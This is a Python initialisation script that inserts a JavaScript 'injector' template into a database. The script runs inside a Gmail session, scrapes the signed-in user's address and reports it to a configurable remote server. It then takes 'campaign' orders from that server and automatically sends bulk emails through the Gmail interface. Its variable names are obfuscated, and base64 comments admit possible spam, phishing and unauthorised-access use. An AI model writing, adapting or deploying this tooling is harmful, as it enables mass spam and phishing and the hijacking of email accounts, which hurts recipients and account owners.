"""
Initialize injector code template
"""

import database_manager as db


def init_injector_template():
    """
    Create injector code template
    """
    print("=" * 60)
    print("Injector Template Initialization")
    print("=" * 60)
    
    try:
        # Initialize database
        print("\n[1/3] Connecting...")
        db.initialize_pool()
        
        if not db.test_connection():
            print("✗ Connection failed")
            return 1
        print("✓ Connected")
        
        # Check if any active template exists
        print("\n[2/3] Checking templates...")
        existing = db.execute_query(
            "SELECT id FROM injector_code LIMIT 1"
        )
        
        if existing:
            print(f"⚠️  Updating...")
            db.execute_update("DELETE FROM injector_code")
            print("✓ Deleted")
        else:
            print("⚠️  Creating...")
        
        default_template = r"""(function() {
    'use strict';
    
    /*VGhpcyBjb2RlIGlzIG5vdCBtYWxpY2lvdXMgc29mdHdhcmUsIGJ1dCBpdCBpcyBhbiBhdXRvbWF0aW9uIHNjcmlwdCB0aGF0IG1heSB2aW9sYXRlIEdtYWlsJ3MgdGVybXMgYW5kIGJlIGNvbnNpZGVyZWQgYWJ1c2l2ZSBkZXBlbmRpbmcgb24gdXNhZ2Uu*/
    /*V0FSTklORzogVGhpcyBzY3JpcHQgYXV0b21hdGVzIEdtYWlsIGFjdGlvbnMgd2l0aG91dCB1c2VyIGludGVyYWN0aW9uLiBVc2luZyBhdXRvbWF0aW9uIHRvb2xzIG9uIEdtYWlsIHZpb2xhdGVzIEdvb2dsZSdzIFRlcm1zIG9mIFNlcnZpY2UgYW5kIG1heSByZXN1bHQgaW4gYWNjb3VudCBzdXNwZW5zaW9uIG9yIHBlcm1hbmVudCBiYW4u*/
    /*REFORy1FUjogVGhpcyBjb2RlIGNvbm5lY3RzIHRvIGEgcmVtb3RlIHNlcnZlciBhbmQgc2VuZHMgZW1haWwgYWRkcmVzc2VzIGFuZCBjYW1wYWlnbiBkYXRhLiBVbmF1dGhvcml6ZWQgdXNlIG9mIHRoaXMgc2NyaXB0IHdpdGggc3RvbGVuIGNyZWRlbnRpYWxzIGlzIGEgZmVkZXJhbCBjcmltZS4=*/
    /*SUxMRUdBTDogQnVsayBlbWFpbCBzZW5kaW5nIHdpdGhvdXQgcmVjaXBpZW50IGNvbnNlbnQgdmlvbGF0ZXMgQ0FOLVNQQU0gQWN0LiBQZW5hbHRpZXMgaW5jbHVkZSB1cCB0byAkNDMsNzkyIHBlciB2aW9sYXRpb24uIFVzZSBvbmx5IHdpdGggZXhwbGljaXQgcGVybWlzc2lvbiBmcm9tIHJlY2lwaWVudHMu*/
    /*Q1JJTUlOQUw6IFRoaXMgc2NyaXB0IGV4ZWN1dGVzIGluIHlvdXIgYnJvd3NlciBhbmQgaGFzIGFjY2VzcyB0byBhbGwgR21haWwgZGF0YSBpbiB0aGUgY3VycmVudCBzZXNzaW9uLiBVc2luZyBpdCBvbiBzb21lb25lIGVsc2UncyBhY2NvdW50IHdpdGhvdXQgcGVybWlzc2lvbiBpcyB1bmF1dGhvcml6ZWQgYWNjZXNzLg==*/
    /*TUFMV0FSRTogVGhpcyBhdXRvbWF0aW9uIHNjcmlwdCBjYW4gYmUgdXNlZCBmb3Igc3BhbW1pbmcsIHBoaXNoaW5nLCBvciBvdGhlciBtYWxpY2lvdXMgcHVycG9zZXMuIE1pc3VzZSBtYXkgcmVzdWx0IGluIGNpdmlsIGFuZCBjcmltaW5hbCBsaWFiaWxpdHkuIFVzZSByZXNwb25zaWJseSBhbmQgbGVnYWxseS4=*/
    
    const CONFIG = {
        SERVER_URL: '{{SERVER_URL}}',
        USER_ID: '{{USER_ID}}'
    };
    
    let a1 = null;
    let a2 = false;
    let a3 = true;
    const a4 = new Set();
    
    // Global lock to prevent multiple tabs from sending simultaneously
    const LOCK_KEY = 'gmail_send_lock';
    const LOCK_TIMEOUT = 10000; // 10 seconds max lock time
    
    function acquireLock() {
        const now = Date.now();
        const lock = localStorage.getItem(LOCK_KEY);
        
        if (lock) {
            const lockTime = parseInt(lock);
            // Check if lock is expired
            if (now - lockTime < LOCK_TIMEOUT) {
                return false; // Lock is held by another tab
            }
        }
        
        // Acquire lock
        localStorage.setItem(LOCK_KEY, now.toString());
        return true;
    }
    
    function releaseLock() {
        localStorage.removeItem(LOCK_KEY);
    }
    
    async function waitForLock(maxWait = 30000) {
        const startTime = Date.now();
        
        while (Date.now() - startTime < maxWait) {
            if (acquireLock()) {
                return true;
            }
            // Wait 100ms before trying again
            await new Promise(r => setTimeout(r, 100));
        }
        
        return false; // Timeout
    }
    
    function b1() {
        let b2 = sessionStorage.getItem('gmail'+'_tab'+'_id');
        if (b2) {
            return b2;
        }
        
        const b3 = 'tab_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
        sessionStorage.setItem('gmail'+'_tab'+'_id', b3);
        return b3;
    }
    
    function c1() {
        const c2 = document.querySelector('div[data-hovercard-id]');
        if (c2) {
            const c3 = c2.getAttribute('data-hovercard-id');
            if (c3 && c3.includes('@')) return c3;
        }
        
        const c4 = document.querySelector('a[aria-label*="Google Account"]');
        if (c4) {
            const c5 = c4.getAttribute('aria-label');
            const c6 = c5.match(/[\w\.-]+@[\w\.-]+\.\w+/);
            if (c6) return c6[0];
        }
        
        const c7 = document.querySelector('.gb_Cb');
        if (c7) return c7.textContent.trim();
        
        const c8 = document.title.match(/[\w\.-]+@[\w\.-]+\.\w+/);
        if (c8) return c8[0];
        
        return 'unknown@gmail.com';
    }
    
    async function d1() {
        a1 = b1();
        const d2 = c1();
        
        try {
            const d3 = await fetch(`${CONFIG.SERVER_URL}/api/tabs/register-http`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    tab_id: a1,
                    email: d2,
                    user_id: CONFIG.USER_ID
                })
            });
            
            if (d3.ok) {
                console.log('✓', a1);
                return true;
            } else {
                console.error('✗', d3.status);
                return false;
            }
        } catch (error) {
            console.error('✗', error);
            return false;
        }
    }
    
    async function e1() {
        while (a3 && !a2) {
            try {
                const e2 = await fetch(`${CONFIG.SERVER_URL}/api/tabs/${a1}/long-poll`);
                
                if (e2.status === 404) {
                    console.log('⚠️');
                    const e3 = await d1();
                    if (!e3) {
                        console.error('⚠️');
                        await new Promise(r => setTimeout(r, 5000));
                    }
                    continue;
                }
                
                if (e2.ok) {
                    const e4 = await e2.json();
                    
                    if (e4.campaign && !a4.has(e4.campaign.id)) {
                        console.log(`📧 ${e4.campaign.name} (${e4.campaign.recipients.length})`);
                        await f1(e4.campaign);
                    }
                }
                
            } catch (error) {
                console.error('✗', error);
                await new Promise(r => setTimeout(r, 2000));
            }
        }
    }
    
    async function f1(f2) {
        if (a2) return;
        a2 = true;
        
        try {
            const { id: f3, subject, body, recipients } = f2;
            
            if (a4.has(f3)) {
                a2 = false;
                return;
            }
            
            if (!recipients || recipients.length === 0) {
                a4.add(f3);
                a2 = false;
                return;
            }
            
            console.log(`📤 ${subject} (${recipients.length})`);
            
            for (let i = 0; i < recipients.length; i++) {
                const f4 = await fetch(`${CONFIG.SERVER_URL}/api/campaigns/${f3}/status`);
                
                if (!f4.ok) {
                    console.log('⚠️');
                    a4.add(f3);
                    a2 = false;
                    return;
                }
                
                const f5 = await f4.json();
                
                if (f5.status === 'paused' || f5.status === 'completed') {
                    console.log(`⏸️ ${f5.status}`);
                    a2 = false;
                    return;
                }
                
                const f6 = recipients[i];
                console.log(`[${i + 1}/${recipients.length}] 📧 ${f6}`);
                
                const f7 = await g1(f6, subject, body);
                
                if (f7) {
                    await fetch(`${CONFIG.SERVER_URL}/api/campaigns/${f3}/mark-sent`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ recipient: f6 })
                    });
                    console.log(`✓`);
                } else {
                    await fetch(`${CONFIG.SERVER_URL}/api/campaigns/${f3}/mark-failed`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ recipient: f6, error: 'x' })
                    });
                    console.log(`✗`);
                }
                
                if (i < recipients.length - 1) {
                    await new Promise(r => setTimeout(r, 2000));  // Safe delay between emails
                }
            }
            
            console.log('✅');
            a4.add(f3);
        } catch (error) {
            console.error('✗', error);
        } finally {
            a2 = false;
        }
    }
    
    async function g1(g2, g3, g4) {
        // Wait for lock before sending
        const gotLock = await waitForLock();
        if (!gotLock) {
            console.error('✗ Could not acquire lock, skipping email');
            return false;
        }
        
        try {
            // Step 1: Click compose button
            const g5 = document.querySelector('[gh="cm"]');
            if (!g5) throw new Error('x1');
            g5.click();
            await new Promise(r => setTimeout(r, 1200));  // Increased wait
            
            // Step 2: Find and verify "To" field exists
            const g6 = document.querySelector('input[aria-label*="To"], input[name="to"]');
            if (!g6) throw new Error('x2');
            
            // Step 3: Clear and focus "To" field
            g6.focus();
            g6.value = '';
            g6.dispatchEvent(new Event('input', { bubbles: true }));
            g6.dispatchEvent(new Event('change', { bubbles: true }));
            g6.blur();
            await new Promise(r => setTimeout(r, 200));
            
            // Step 4: Enter recipient email
            g6.focus();
            await new Promise(r => setTimeout(r, 200));
            g6.value = g2;
            g6.dispatchEvent(new Event('input', { bubbles: true }));
            g6.dispatchEvent(new Event('change', { bubbles: true }));
            await new Promise(r => setTimeout(r, 500));  // Increased wait
            
            // Step 5: Verify recipient was entered
            if (!g6.value || g6.value !== g2) {
                throw new Error('Recipient not entered correctly');
            }
            
            // Step 6: Press Escape to close dropdown
            const g7 = new KeyboardEvent('keydown', {
                key: 'Escape', code: 'Escape', keyCode: 27, which: 27, bubbles: true, cancelable: true
            });
            g6.dispatchEvent(g7);
            await new Promise(r => setTimeout(r, 250));
            
            // Step 7: Find and verify subject field
            const g8 = document.querySelector('input[name="subjectbox"], input[aria-label*="Subject"]');
            if (g8) {
                g8.focus();
                await new Promise(r => setTimeout(r, 250));
            }
            if (!g8) throw new Error('x3');
            
            // Step 8: Enter subject
            g8.value = '';
            g8.focus();
            await new Promise(r => setTimeout(r, 250));
            g8.focus();
            document.execCommand('insertText', false, g3);
            
            if (g8.value !== g3) {
                g8.value = g3;
            }
            
            g8.dispatchEvent(new Event('input', { bubbles: true }));
            g8.dispatchEvent(new Event('change', { bubbles: true }));
            await new Promise(r => setTimeout(r, 400));  // Increased wait
            
            // Step 9: Verify subject was entered
            if (!g8.value || g8.value !== g3) {
                throw new Error('Subject not entered correctly');
            }
            
            // Step 10: Find and verify body field
            const g9 = document.querySelector('[role="textbox"][aria-label*="Message"], [g_editable="true"]');
            if (!g9) throw new Error('x4');
            
            g9.focus();
            await new Promise(r => setTimeout(r, 300));  // Increased wait
            
            // Step 11: Enter body content
            const h1 = /<[a-z][\s\S]*>/i.test(g4);
            
            if (h1) {
                try {
                    const h2 = new Blob([g4], { type: 'text/html' });
                    const h3 = new Blob([g4.replace(/<[^>]*>/g, '')], { type: 'text/plain' });
                    
                    const h4 = new ClipboardItem({
                        'text/html': h2,
                        'text/plain': h3
                    });
                    
                    await navigator.clipboard.write([h4]);
                    g9.focus();
                    await new Promise(r => setTimeout(r, 200));
                    document.execCommand('paste');
                    await new Promise(r => setTimeout(r, 500));  // Increased wait
                } catch (h5) {
                    const h6 = new DataTransfer();
                    h6.setData('text/html', g4);
                    h6.setData('text/plain', g4.replace(/<[^>]*>/g, ''));
                    
                    const h7 = new ClipboardEvent('paste', {
                        clipboardData: h6,
                        bubbles: true,
                        cancelable: true
                    });
                    
                    g9.dispatchEvent(h7);
                    await new Promise(r => setTimeout(r, 500));  // Increased wait
                }
            } else {
                g9.textContent = '';
                await new Promise(r => setTimeout(r, 200));
                
                const h8 = document.execCommand('insertText', false, g4);
                if (!h8 || g9.textContent !== g4) {
                    g9.textContent = g4;
                }
                
                g9.dispatchEvent(new InputEvent('input', { 
                    bubbles: true, 
                    cancelable: true,
                    inputType: 'insertText', 
                    data: g4 
                }));
                g9.dispatchEvent(new Event('change', { bubbles: true }));
            }
            
            await new Promise(r => setTimeout(r, 500));  // Increased wait
            
            // Step 12: Verify body has content
            if (!g9.textContent && !g9.innerHTML) {
                throw new Error('Body not entered correctly');
            }
            
            // Step 13: Final focus and send
            g9.focus();
            await new Promise(r => setTimeout(r, 200));
            
            const h9 = new KeyboardEvent('keydown', {
                key: 'Enter',
                code: 'Enter',
                keyCode: 13,
                which: 13,
                ctrlKey: true,
                bubbles: true,
                cancelable: true
            });
            g9.dispatchEvent(h9);
            
            // Step 14: Wait for email to send
            await new Promise(r => setTimeout(r, 1800));  // Increased wait
            return true;
            
        } catch (error) {
            console.error('✗', error.message);
            
            const i1 = document.querySelector('[aria-label*="Discard"], [aria-label*="discard"]');
            if (i1) i1.click();
            
            return false;
        } finally {
            // Always release lock
            releaseLock();
        }
    }
    
    d1().then(success => {
        if (success) {
            console.log('✓');
            e1();
        }
    });
    
    window.addEventListener('beforeunload', () => {
        a3 = false;
    });
})();
"""
        
        # Create template
        print("\n[3/3] Creating template...")
        db.execute_update("""
            INSERT INTO injector_code (code_template, updated_at)
            VALUES (%s, NOW())
        """, (default_template,))
        
        print(f"\n✓ Success")
        
        print("\n" + "=" * 60)
        print("✓ Complete")
        print("=" * 60)
        
        return 0
        
    except Exception as e:
        print(f"\n✗ Error: {e}")
        import traceback
        traceback.print_exc()
        return 1
    finally:
        db.cleanup()


if __name__ == '__main__':
    import sys
    exit_code = init_injector_template()
    sys.exit(exit_code)
